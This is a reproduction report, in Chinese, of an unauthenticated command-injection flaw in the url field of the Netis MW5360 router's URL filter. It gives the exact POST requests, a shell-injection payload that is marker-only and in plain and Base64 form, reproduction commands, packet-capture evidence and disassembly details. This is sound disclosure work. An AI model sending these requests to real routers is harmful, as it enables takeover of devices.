# VULN-mw5360-44-cmdinj-urlfilter-url —— Netis MW5360 V1.0.1.7563 未授权 urlFilterList url 字段命令注入（cscripts filter.sh）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：厂商 `/bin/script/*.sh` 全是指向 `/bin/script/cscripts`（MIPS32-LE ELF，173.2 KB）的
  符号链接。`filter.sh` 分支 `setUrlFilter`（0x4079d0）把 URL 过滤记录里的 `url` 字段
  （记录内偏移 0x21）不加引号地拼进
  `RunSystemCmd("%s -A %s -m url --urlstr %s %s %s -j %s", prog[j], "URLFILTER", rec+0x21, tbuf, dbuf, rule[rec[0x20]])`
  （0x407c60，格式串 0x423094，`filter.c` 行 0xe1）。`RunSystemCmd` 最后把格式化后的整条
  字符串交给 `/bin/sh`，一个 `;` 即可断句并执行后续命令 —— **CWE-78**（OS Command Injection）。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi`，两条请求：
  1) `mode_name=skk_set&app=url_filter&wl_link=0&urlFilterList=add&urlFilterList_set=add&url=base64(payload)&day=1,2,3,4,5,6,7&time=0,0,23,59&comment=Yw%3D%3D`
     —— `skk_set`（0x419790）→ loop_set（0x4193b4）遍历 setter 表 0x43b2a0（20 字节表项
     `{name, h1, h2, w3, w4}`）；第 36 项 `urlFilterList` = {name 0x428178, h1=0, h2=0,
     w3 槽 0x43b57c 由 R_MIPS_REL32 重定位为 libapmib 的 `ex_filter`（0x4d238，
     "/bin/script/filter.sh"）, w4=0}。同一请求里 setTblList → loop_setTbl（0x41552c）把
     `url` Base64decode 后写进 urlFilterList 记录；随后 loop_set 对
     `entry[2]==0 && entry[3]!=0` 的表项组 argv `{entry[3], NULL}` 并调
     `shell_exec`（0x419734 → 0x429c70 PLT thunk → libapmib `shell_exec`）—— 同一请求
     就执行 `/bin/script/filter.sh`。
  2) `mode_name=skk_set&app=url_filter&wl_link=0&url_filter_arg_set=1&urlFilterEnabled=1&urlFilterMode=0`
     —— setter 表第 35 项 `url_filter_arg_set`（name 0x428164，w3 槽 0x43b568 同样是
     R_MIPS_REL32 → `ex_filter`）写 `urlFilterEnabled`/`urlFilterMode`（oid 0x1c3 / 0x1c4）
     并再次触发 `shell_exec("/bin/script/filter.sh")`。
  全程不带 Cookie，`skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` 返回
  `"login_flag":"0"`。
- 证据：
  - `evidence/VULN-mw5360-44-cmdinj-urlfilter-url.pcap` —— 96 帧，49116 字节，sha256
    `74b2a52fa3109a0788ddc43e24001abe2f1c0b44656ca4577364d8d7f5bcf390`，
    本次运行 nonce `RV-3fb6bc664d0475ed360fff2a`（PCAP 原始字节中出现 5 次，即 5 个请求的
    `X-Repro-Nonce` 头；全段无 `Cookie:` 头）
  - `poc/vuln-mw5360-44-cmdinj-urlfilter-url.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**
  （网络可达、无需认证、无需交互；命令以 cgi 进程身份在路由器上执行）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。`skk_set.cgi` 在默认 MIB 下的未授权可达性与 VULN-mw5360-11（同一
  `skk_set` 入口）一致。
- **无需非默认配置**：容器出厂状态即可触发。`urlFilterEnabled` 默认是 0，PoC 自己用
  `url_filter_arg_set=1&urlFilterEnabled=1&urlFilterMode=0` 打开；`urlFilterNum` 由
  `urlFilterList=add` 自动加 1（实测 1 → 2）。
- **记录与字段**：`urlFilterList` = mib_table oid 0x81c6，type 0x18，size 0xfa8
  （24 条 × 0xa7 字节记录；cscripts 的 `memset(rec, 0, 0xa7)`）。记录内：`rule` 在
  rec+0x20（0=DROP，1=ACCEPT），`url` 在 rec+0x21（到 `day` 掩码 rec+0xa0 之前都是它的
  空间，本次 payload 50 字节）；`day` 掩码 rec+0xa0，时间段 rec+0xa3。
- **字段写入不过滤字符**：`url` 是 type 0x10（Base64）字段，loop_setTbl 把 Base64decode
  出来的字节 `strcpy` 进记录（VULN-mw5360-23 已证该路径无字符检查）。
- **payload**：`x;echo${IFS}RV-3fb6bc664d0475ed360fff2a>/tmp/r44;#`（50 字节，完整 nonce）。
  shell 看到的是
  `iptables -A URLFILTER -m url --urlstr x; echo ... > /tmp/r44; # -m time ... -j DROP`，
  `#` 把余下的 `-m time ...` 注释掉。
- **lab 的 binfmt 限制（lab 特有，必须披露）**：本镜像容器里 vendor `filter.sh`（cscripts 的
  ELF，`e_ident[8]=1`）不能被 `/bin/sh` 直接 exec —— qemu-mipsel 的 binfmt_misc magic 要求
  `e_ident[8]=0`，netis.cgi 的 `shell_exec("/bin/script/filter.sh")` 在本 lab 里以
  exec-format 错误失败。PoC 因此用

      docker exec mw5360_cscr2_5 /hostbin/busybox timeout 12 \
          /qemu-mipsel-static /bin/script/filter.sh

  直接跑同一个 vendor 脚本（就是 loop_set 0x419734 的 shell_exec 要跑的那一个）。真实设备上
  这一步由 netis.cgi 自己在该 skk_set 请求里经 shell_exec → `system()` 完成，不需要任何容器
  操作。
- **同函数其他 sink（未单列条目）**：`setUrlFilter` 还有
  `%s -A %s -m url --allurl -j DROP`（0x4230bc，mode==0 时，在记录循环之后）。
  时间/星期字符串来自 `%02d` 数字格式化，不可注入。本条只动态验证 `url` 字段。
- **与已有条目不同根因**：VULN-mw5360-23 是同一个 `urlFilterList` setter 里 `comment`/`url`
  的越界写（netis.cgi 的 loop_setTbl 0x416020）；本条是 cscripts `filter.sh` 的
  `setUrlFilter` 把 `url` 拼进 shell 命令（CWE-78），不同二进制、不同函数。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`；命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563`，sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacbcef6e5729421996c2025f`；`/bin/script/cscripts`
  sha256 `db1785468dd2ac6080c9b3262340c307ce48be49f652bd7eb23dc60b7559f982`
- 容器：`docker run -itdP --name mw5360_cscr2_5 $IMG`，`docker port mw5360_cscr2_5 80/tcp`
  → 宿主端口 56609；`/login.html` 返回 200 后开始
- 观测：容器只 `EXPOSE 80/tcp`，PoC 用
  `docker exec mw5360_cscr2_5 /hostbin/busybox sh -c "cat /tmp/r44"` 读容器内标记文件
  （lab 观测手段，不是漏洞的一部分）

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 全新容器（按 tag 取镜像 ID，避免写出脱敏的命名空间前缀）
IMG=$(docker images --format '{{.ID}} {{.Tag}}' | awk '$2=="1.0.1.7563"{print $1; exit}')
docker run -itdP --name mw5360_cscr2_5 "$IMG"
PORT=$(docker port mw5360_cscr2_5 80/tcp | sed 's/.*://')
# 有界等待就绪：轮询 180 次，每次 curl 自带 2s 超时，不裸 sleep
code=000; for i in $(seq 1 180); do code=$(curl -s --noproxy '*' --max-time 2 -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.html); [ "$code" = "200" ] && break; done; echo ready=$code

# 2) 手动跑 PoC（可选）
python3 poc/vuln-mw5360-44-cmdinj-urlfilter-url.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（写 MANIFEST 即 PASS）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-44-cmdinj-urlfilter-url.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-44-cmdinj-urlfilter-url \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-44-cmdinj-urlfilter-url.pcap`，96 帧，49116 字节
- sha256：`74b2a52fa3109a0788ddc43e24001abe2f1c0b44656ca4577364d8d7f5bcf390`
- nonce：`RV-3fb6bc664d0475ed360fff2a`，PCAP 原始字节出现 5 次（5 个请求的
  `X-Repro-Nonce` 头；全段无 `Cookie:` 头）
- 请求/响应帧（`tshark -r ... -d tcp.port==56609,http -Y http`）：

```
frame   5  GET  /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState  -> frame 25  200
frame  34  POST /cgi-bin/skk_set.cgi  body=mode_name=skk_set&app=url_filter&wl_link=0&
             urlFilterList=add&urlFilterList_set=add&url=ZXhhbXBsZS5jb20%3D&day=1%2C2%2C3%2C4%2C5%2C6%2C7&
             time=0%2C0%2C23%2C59&comment=Yw%3D%3D                                    -> frame 39  200
frame  49  POST /cgi-bin/skk_set.cgi  body=mode_name=skk_set&app=url_filter&wl_link=0&
             url_filter_arg_set=1&urlFilterEnabled=1&urlFilterMode=0                  -> frame 53  200
frame  62  POST /cgi-bin/skk_set.cgi  body=mode_name=skk_set&app=url_filter&wl_link=0&
             urlFilterList=add&urlFilterList_set=add&url=eDtlY2hvJHtJRlN9UlYtM2ZiNmJjNjY0ZDA0NzVl
             ZDM2MGZmZjJhPi90bXAvcjQ0OyM%3D&day=1%2C2%2C3%2C4%2C5%2C6%2C7&time=0%2C0%2C23%2C59&
             comment=Yw%3D%3D                                                        -> frame 67  200
frame  75  GET  /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=url_filter  -> frame 93  200
```

- frame 62 的 `url` 参数解码后是 `x;echo${IFS}RV-3fb6bc664d0475ed360fff2a>/tmp/r44;#`
- frame 34 的 `url` 参数解码后是 `example.com`（对照）

### 5.2 PoC 输出（本次抓包 run，同 nonce）

```
[PASS] baseline: marker absent / does not contain this run's nonce: marker=/tmp/r44 content=''
[PASS] unauthenticated: routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] control: benign rule url=example.com -> SUCCESS, filter.sh writes no nonce: add HTTP 200 '["SUCCESS"]' enable HTTP 200 '["SUCCESS"]' marker=''
[PASS] control: payload stored in MIB but filter.sh not run -> no nonce: HTTP 200 body='["SUCCESS"]' marker=''
[PASS] urlFilterList record url equals base64(payload) (skk_get): HTTP 200 payload_len=50
filter.sh output tail: ' found\n/bin/iptables: line 2: syntax error: unexpected word (expecting ")")\n/bin/ip6tables: line 1: \x7fELF\x01\x01\x01\x01\x02\x08\x01\x15@4\x05\x10p4: not found\n/bin/ip6tables: line 3: syntax error: unexpected word (expecting ")")\n'
[PASS] trigger: filter.sh ran the injected command - marker contains the nonce: marker=/tmp/r44 content='RV-3fb6bc664d0475ed360fff2a'
REPRO_VERDICT: PASS ...
```

（`filter.sh output tail` 里的 syntax error 是 lab 的 binfmt 限制：vendor `/bin/iptables`
等二进制 `e_ident[8]=1` 不能直接 exec，shell 把它当脚本读；注入的 `;` 让 shell 先跑 `echo`
再走到 `iptables`。）

### 5.3 关键响应 / 产物

- `skk_set.cgi` 三次响应 body 均为 `["SUCCESS"]`（frame 39 / 53 / 67）
- 触发前 `skk_get.cgi?app=url_filter`（frame 93）的 JSON：

```
"urlFilterEnabled":"1","urlFilterMode":"0","urlFilterNum":"2","urlFilterList":[
 {"id":"1","comment":"Yw==","rule":"0","url":"ZXhhbXBsZS5jb20=","day":"1","time":"00:00-578:09",},
 {"id":"2","comment":"Yw==","rule":"0","url":"eDtlY2hvJHtJRlN9UlYtM2ZiNmJjNjY0ZDA0NzVlZDM2MGZmZjJhPi90bXAvcjQ0OyM=","day":"1","time":"00:00-578:09",},]
```

  第 2 条记录的 `url` 就是 payload 的 base64 —— 证明提交值确实写进 urlFilterList
  （oid 0x81c6）记录 2 的 url 字段（rec+0x21），`setUrlFilter` 再 `apmib_get(0x81c6)`
  读回并送进 `RunSystemCmd`
- 触发后容器内 `/tmp/r44` 内容精确等于本次 nonce `RV-3fb6bc664d0475ed360fff2a`

### 5.4 静态依据

`/bin/script/cscripts`（MIPS32-LE，基址 0x400000）：

- 脚本分发表 0x43b290（8 字节表项 {name, fn}）：第 6 项 `filter.sh` → 0x407d38；
  0x407d38 依次 `jal 0x406af0`、`0x406e84`、`0x407440`、`0x4079d0`（setUrlFilter）
- `setUrlFilter`（0x4079d0）：
  - 0x407a34 `apmib_get(0x1c3, fp+0x3c)` —— urlFilterEnabled（1 字节）
  - 0x407a48 `apmib_get(0x1c4, fp+0x44)` —— urlFilterMode（1 字节）
  - 0x407a5c `apmib_get(0x1c5, fp+0x40)` —— urlFilterNum（1 字节）
  - 0x407ae8 `urlFilterEnabled == 0` → 直接返回（0x407d20）
  - 0x407b4c 起 `i = 1`，循环条件 0x407c90..0x407c9c（`i <= urlFilterNum`）：
    - 0x407b5c `memset(rec=fp+0xc8, 0, 0xa7)`；`rec[0] = i`
    - 0x407b90 `apmib_get(0x81c6, rec)` —— 读 urlFilterList 第 i 条记录
    - 0x407bac `0x411d6c(rec+0xa3, fp+0x88)` —— 生成
      `-m time --timestart %02d:%02d --timestop %02d:%02d`（0x4262c8）
    - 0x407bc4 `lw 0x168($fp)`（= rec+0xa0 的 day 掩码）高位处理后 →
      0x407bd0 `0x411efc(mask, fp+0x48)` —— 生成 `-m time --weekdays ...`（0x426318）
    - 0x407be4..0x407c7c `j = 0..1`：
      - 0x407bf0/0x407b70 v0 = `table[0x43b428 + j*4]` = {"iptables", "ip6tables"}（0x422cf0/0x422cfc）
      - 0x407bfc lbu `rec[0x20]`（rule）→ 0x43b420 表 = {"DROP", "ACCEPT", …}（0x422ce0/0x422ce8）
      - 0x407c60 `RunSystemCmd(0x423094 = "%s -A %s -m url --urlstr %s %s %s -j %s",
        prog, "URLFILTER"(0x423088, fp+0x38), rec+0x21, fp+0x88, fp+0x48, rule)`，行号 0xe1，
        func "setUrlFilter"（0x42310c），file "filter.c"（0x422d40）
  - 0x407cb0..0x407d10：若 `urlFilterMode == 0`，对 j=0..1 再调
    `RunSystemCmd(0x4230bc = "%s -A %s -m url --allurl -j DROP", prog, "URLFILTER")`
- `/bin/netis.cgi.mips`（基址 0x400000）：
  - `skk_set` 0x419790 → 0x4197d0 `jal 0x4193b4`（loop_set）遍历 setter 表 0x43b2a0
    （20 字节表项 {name, h1, h2, w3, w4}）：
    - 第 35 项 = {name 0x428164 "url_filter_arg_set", h1=0, h2=0, w3 槽 0x43b568}
    - 第 36 项 = {name 0x428178 "urlFilterList", h1=0, h2=0, w3 槽 0x43b57c}
    - 两个 w3 槽都有 R_MIPS_REL32（type 3）重定位，符号 `ex_filter`
      （libapmib 0x4d238 = 字符串 `/bin/script/filter.sh`）
  - loop_set 尾段 0x4196c0..0x419734：entry[2]==0 且 entry[3]!=0 → 组
    `argv = {entry[3], NULL}`，0x419734 `jal 0x429c70`；0x429c70 是 PLT thunk
    （GOT 0x43a658，R_MIPS_JUMP_SLOT 符号 `shell_exec`）。
  - 写入记录：0x41653c（setTblList）→ loop_setTbl（0x41552c）按表单字段名查
    url_filter 的记录描述表，`url`（type 0x10 Base64）被 Base64decode 后 `strcpy` 进
    pMib 记录（见 VULN-mw5360-23）。
  - `RunSystemCmd`（netis.cgi GOT 0x43a824）= libapmib 导出，内部 `vsnprintf` 后
    `system()`；`%s` 没有任何引号/转义，`;` 直接断句。
- libapmib `mib_table`（0x49bcc 起）：0x1c3 urlFilterEnabled size 1；
  0x1c4 urlFilterMode size 1；0x1c5 urlFilterNum size 1；0x81c6 urlFilterList type 0x18
  size 0xfa8。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 读 `/tmp/r44` | 不含本次 nonce | 空（文件不存在） |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 1 | 加一条 url=example.com 的规则 + 开开关 + 跑 filter.sh | 都 `["SUCCESS"]`，无 nonce 落盘 | `["SUCCESS"]`，marker 空 |
| 对照 2 | 加 payload 规则后不跑 filter.sh | `["SUCCESS"]`，无 nonce 落盘 | `["SUCCESS"]`，marker 空 |
| 字段确认 | `GET skk_get.cgi?app=url_filter` | 记录 2 `url` == base64(payload) | 命中 |
| 触发 | 跑 filter.sh（qemu 直接调用） | `/tmp/r44` == 本次 nonce | `RV-3fb6bc664d0475ed360fff2a` |

判定：同时满足「对照不落 nonce + 触发后 `/tmp/r44` 精确等于本次 nonce + PCAP 含本次 nonce」
→ PASS（repro-verify 严格判读，exit 0）。

## 7. 没测 / 未成功的部分（如实边界）

- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上 vendor
  iptables 的实际行为未测。
- **触发步骤在 lab 由 PoC 代跑 vendor 脚本**（binfmt 限制，见 §2）；真机上由 netis.cgi 的
  loop_set 在同一请求内经 `shell_exec("/bin/script/filter.sh")` 完成。
- **只验证 `urlFilterList=add` 一路**：`mod`/`del` 动作、`urlFilterMode != 0` 的
  `--allurl` 分支、`day`/`time` 的编码细节未展开（读回的 `time` 显示 `00:00-578:09`，
  说明我们提交的 `0,0,23,59` 编码与设备读回格式不同，但不影响 `url` 注入）。
- **未测 url 字段的最大长度边界**（本次 payload 50 字节）。
- **未穷举 cscripts 其它 subcommand 的其它字段**。
- **未测认证态**（带 session 的请求）以及 `skk_set` 其它表项是否同样可达。
- **未测 MIB 持久化**（apmib 保存到 flash）对重启后行为的影响。

## 8. 参考

- 静态工具：`agents/cscr2/`（capstone 脚本：dump_tables.py、csd.py、netis_relocs.py、
  mibtable.py、dump_setter.py）
- 同固件其他交付：`REPORT-VULN-mw5360-23-oobw-urlfilter-comment.md`（同 urlFilterList
  setter 的越界写）、`REPORT-VULN-mw5360-34-cmdinj-ntpservip.md`、
  `REPORT-VULN-mw5360-35-cmdinj-password-chpasswd.md`、
  `REPORT-VULN-mw5360-36-cmdinj-devicename-hostname.md`（同轮 cscripts 注入）、
  `REPORT-VULN-mw5360-11-unauth-passwd-change.md`（同 skk_set 未授权入口）
